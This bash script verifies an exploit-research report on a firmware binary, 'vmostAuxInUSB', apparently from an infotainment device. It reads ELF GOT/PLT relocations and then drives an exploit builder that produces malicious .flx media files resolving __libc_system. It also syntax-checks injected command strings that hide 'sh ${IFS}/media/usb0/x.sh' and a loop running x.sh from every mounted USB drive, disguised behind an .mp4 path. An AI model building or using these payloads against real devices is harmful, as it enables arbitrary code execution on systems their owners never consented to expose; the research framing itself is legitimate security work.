#!/usr/bin/env bash
# Read-only verification of the address/call-site facts in REPORT.md.
# Writes only under research/flic-argsite-2026-12-26/evidence/.
set -euo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
REPO="$(cd "$HERE/../.." && pwd)"
BIN="$REPO/extract/afs_root/1410191851/app_fs/media/bin/vmostAuxInUSB"
OUT="$HERE/evidence/facts.txt"
{
  echo "== hashes"
  sha256sum "$BIN"
  echo
  echo "== ELF header / dynamic"
  readelf -h "$BIN" | grep -E 'Type:|Machine:|Entry point'
  readelf -d --wide "$BIN" | grep -E 'PLTGOT|PLTRELSZ|JMPREL|STRTAB|SYMTAB|VERSYM|RELRO'
  echo
  echo "== LOAD segments"
  readelf -l --wide "$BIN" | grep -E 'LOAD|GNU_RELRO'
  echo
  echo "== candidate GOT/PLT relocations"
  readelf -r --wide "$BIN" | grep -E ' (g_file_test|g_free|g_uri_unescape_string|g_utf8_validate|g_str_has_prefix|guess_and_convert_string_by_prio|strlen)$'
  echo
  echo "== GOT index n (DT_PLTGOT=0x19720c)"
  python3 - "$BIN" <<'PY'
import subprocess, re, sys
binp=sys.argv[1]
out=subprocess.run(['readelf','-r','--wide',binp],capture_output=True,text=True).stdout
base=0x19720c
for ln in out.splitlines():
    m=re.match(r'\s*([0-9a-f]+)\s+[0-9a-f]+\s+R_ARM_JUMP_SLOT\s+([0-9a-f]+)\s+(\S+)',ln)
    if m and m.group(3) in {'g_file_test','g_free','g_uri_unescape_string','g_utf8_validate','g_str_has_prefix','guess_and_convert_string_by_prio','strlen'}:
        got=int(m.group(1),16); plt=int(m.group(2),16); n=(got-base-12)//4
        print(f"{m.group(3):38s} got={got:#08x} plt={plt:#08x} n={n}")
PY
  echo
  echo "== r2 xrefs (from evidence/r2_xrefs.log)"
  grep -E 'axt|CALL' "$HERE/r2_xrefs.log" | grep -E 'g_file_test|g_uri_unescape_string|g_utf8_validate|g_free' || true
  echo
  echo "== resolver payload build checks (current flic_stock.py)"
  for sym in g_uri_unescape_string g_file_test g_utf8_validate; do
    python3 "$REPO/exploit/flic_stock/flic_stock.py" \
      --out "$HERE/evidence/recheck_${sym}.flx" --pre-frames 300 resolver \
      --main "$BIN" --arm-symbol "$sym" --symbol __libc_system 2>&1 | tail -1
  done
  echo
  echo "== fill-relocs failures (expected with current scratch layout)"
  for sym in g_uri_unescape_string g_file_test g_utf8_validate; do
    set +e
    python3 "$REPO/exploit/flic_stock/flic_stock.py" \
      --out "$HERE/evidence/recheck_${sym}_fill.flx" --pre-frames 300 resolver \
      --main "$BIN" --arm-symbol "$sym" --symbol __libc_system --fill-relocs 2>&1 | tail -1
    set -e
  done
  echo
  echo "== embedded shell command syntax checks (dash -n)"
  for cmd in \
    '/media/usb0/a;sh${IFS}/media/usb0/x.sh;#/p/p.mp4' \
    '/media/usb0/a;for d in $(ls${IFS}/media);do sh${IFS}/media/$d/x.sh;done;#/p/p.mp4'; do
    if sh -n -c "$cmd" 2>/dev/null; then echo "SYNTAX_OK: $cmd"; else echo "SYNTAX_FAIL: $cmd"; fi
  done
} > "$OUT" 2>&1
cat "$OUT"
